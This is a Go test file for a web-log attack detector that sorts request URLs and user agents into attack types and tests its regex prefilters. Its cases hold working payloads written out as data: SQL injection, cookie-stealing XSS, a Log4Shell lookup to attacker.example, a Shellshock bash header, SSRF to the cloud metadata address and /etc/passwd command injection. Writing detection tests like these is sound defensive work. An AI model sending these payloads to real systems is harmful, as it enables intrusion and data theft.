package attacks

import (
	"math/rand/v2"
	"regexp"
	"strings"
	"testing"
)

func TestFind(t *testing.T) {
	const site = "https://shop.example.com:443"
	cases := []struct {
		url, ua string
		want    string
	}{
		{site + "/products?id=1%27%20OR%20%271%27%3D%271", "", SQLi},
		{site + "/products?id=1+union+all+select+null,version()--", "", SQLi},
		{site + "/products?id=1%2527%2520or%25201%253D1--", "", SQLi}, // encoded twice
		{site + "/items?sort=(select+sleep(5))", "", SQLi},
		{site + "/a?id=1;DROP TABLE users", "", SQLi},
		{site + "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", "", XSS},
		{site + "/search?q=%22%3E%3Cimg+src%3Dx+onerror%3Dalert(document.cookie)%3E", "", XSS},
		{site + "/go?next=javascript:alert(1)", "", XSS},
		{site + "/download?file=../../../../etc/passwd", "", Traversal},
		{site + "/download?file=..%5c..%5c..%5cwindows%5cwin.ini", "", Traversal},
		{site + "/page?inc=php://filter/convert.base64-encode/resource=index.php", "", Inclusion},
		{site + "/", "${jndi:ldap://attacker.example/a}", Log4Shell},
		{site + "/?x=%24%7B%24%7Blower%3Aj%7Dndi%3Aldap%3A%2F%2Fa.example%2Fx%7D", "", Log4Shell},
		{site + "/cgi-bin/status", "() { :; }; /bin/bash -c 'id'", Shellshock},
		{site + "/fetch?url=http://169.254.169.254/latest/meta-data/iam/", "", SSRF},
		{site + "/proxy?to=http://localhost:8080/admin", "", SSRF},
		{site + "/ping?host=127.0.0.1;cat%20/etc/passwd", "", Command + ", " + Traversal},
		{site + "/run?x=%60whoami%60", "", Command},
		{site + "/hello?name={{7*7}}", "", Template},
		{site + "/r?to=%0d%0aSet-Cookie:%20a=b", "", CRLF},
		{site + "/login?user[$ne]=x", "", NoSQL},
		// Not attacks.
		{site + "/search?q=rock+and+roll", "", ""},
		{site + "/search?q=salt+%26+pepper", "", ""},
		{site + "/products/42?color=red&size=m", "", ""},
		{site + "/blog/o-reilly-and-sons", "", ""},
		{site + "/a;jsessionid=0123456789?id=5", "", ""},
		{site + "/docs/../guide", "", ""},
		{site + "/search?q=what+is+1+or+2", "", ""},
		{site + "/", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36", ""},
		{site + "/api?callback=onload", "", ""},
	}
	for _, c := range cases {
		if got := strings.Join(Find(c.url, c.ua), ", "); got != c.want {
			t.Errorf("%s %q:\n got %q\nwant %q", c.url, c.ua, got, c.want)
		}
	}
}

// Nothing Find finds is missed by the prefilters a query runs first.
func TestPrefilter(t *testing.T) {
	ur := regexp.MustCompile("(?i)" + URLPrefilter)
	ar := regexp.MustCompile("(?i)" + UAPrefilter)
	for _, c := range [][2]string{
		{"/products?id=1' OR '1'='1", ""}, {"/a?id=1 or 1=1", ""}, {"/a?id=1+or+1=1", ""}, {"/a?id=1/*!50000union*/", ""},
		{"/a?q=<script>", ""}, {"/a?q=x onerror=alert(1)", ""}, {"/d?f=../../etc/passwd", ""}, {"/p?i=php://input", ""},
		{"/", "${jndi:ldap://a.example/x}"}, {"/", "() { :; }; echo"}, {"/f?u=http://169.254.169.254/", ""},
		{"/p?h=1.2.3.4;cat /etc/passwd", ""}, {"/p?h=x&&whoami ", ""}, {"/h?n={{7*7}}", ""}, {"/r?t=%0d%0aX-A: b", ""},
		{"/l?u[$ne]=x", ""}, {"/x?f=c:\\windows\\win.ini", ""}, {"/s?x=1;drop table t", ""},
	} {
		if len(Find(c[0], c[1])) == 0 {
			t.Errorf("%q %q: nothing found", c[0], c[1])
		}
		if !ur.MatchString(c[0]) && !ar.MatchString(c[1]) {
			t.Errorf("%q %q: the prefilters skip it", c[0], c[1])
		}
	}
	if ar.MatchString("Mozilla/5.0 (Windows NT 10.0; Win64; x64)") {
		t.Error("the user agent prefilter takes an ordinary browser")
	}
	// Else every request is read in full, which takes a big log minutes.
	for _, u := range []string{"https://shop.example.com:443/products/42?color=red&size=m", "http://a.example/", "wss://a.example:443/live"} {
		if ur.MatchString(u) {
			t.Errorf("%q: the URL prefilter takes an ordinary request", u)
		}
	}
}

// The same for URLs put together from the pieces attacks are made of, in
// any order.
func TestPrefilterPieces(t *testing.T) {
	ur := regexp.MustCompile("(?i)" + URLPrefilter)
	ar := regexp.MustCompile("(?i)" + UAPrefilter)
	pieces := []string{
		" ", "+", "+", "=", "=", "/", ":", "://", "//", ".", ",", "-", "#", "&", "&&", "?", "0", "1", "7", "a", "x-a", "%20", "%0a", "%2b", "%",
		"'", "\"", "`", ";", "|", "$", "(", ")", "{", "}", "[", "]", "<", ">", "*", "\\", "..", "../", "--",
		"union", "all", "select", "distinct", "or", "OR", "and", "like", "sleep", "benchmark", "waitfor", "delay", "drop", "exec",
		"information_schema", "xp_cmdshell", "sysobjects", "pg_catalog.", "load_file", "into", "outfile", "dumpfile", "extractvalue", "updatexml",
		"jndi:", "lower:", "ne", "where", "id", "cat", "whoami", "config", "self",
		"http", "https", "gopher", "dict", "file:/", "file", "php", "expect", "phar", "zip", "data:text/html", "base64",
		"127.0.0.1", "localhost", "0.0.0.0", "::1", "169.254.169.254", "metadata.google.internal", "100.100.100.200", "fd00:ec2::254",
		"etc/passwd", "/etc/shadow", "c:", "windows", "win.ini", "boot.ini", "/proc/self/",
		"script", "iframe", "svg", "javascript", "onerror", "onload", "document.cookie", "alert", "set-cookie",
	}
	rnd := rand.New(rand.NewPCG(1, 2))
	found := 0
	for range 30_000 {
		s := ""
		for range 2 + rnd.IntN(6) {
			s += pieces[rnd.IntN(len(pieces))]
		}
		for _, c := range [][2]string{{s, ""}, {"https://a.example:443/x?" + s, ""}, {"/", s}} {
			if len(Find(c[0], c[1])) == 0 {
				continue
			}
			found++
			if !ur.MatchString(c[0]) && !ar.MatchString(c[1]) {
				t.Fatalf("%q %q is %v: the prefilters skip it", c[0], c[1], Find(c[0], c[1]))
			}
		}
	}
	if found < 1000 {
		t.Errorf("only %d attacks tried", found)
	}
}

func TestLimits(t *testing.T) {
	if len(Find(strings.Repeat("a", MaxInput)+"?q=<script>", "")) != 0 {
		t.Error("read past MaxInput")
	}
	if got := Find("/x?q=%zz<script>", ""); len(got) != 1 || got[0] != XSS {
		t.Errorf("a bad escape: %v", got)
	}
}
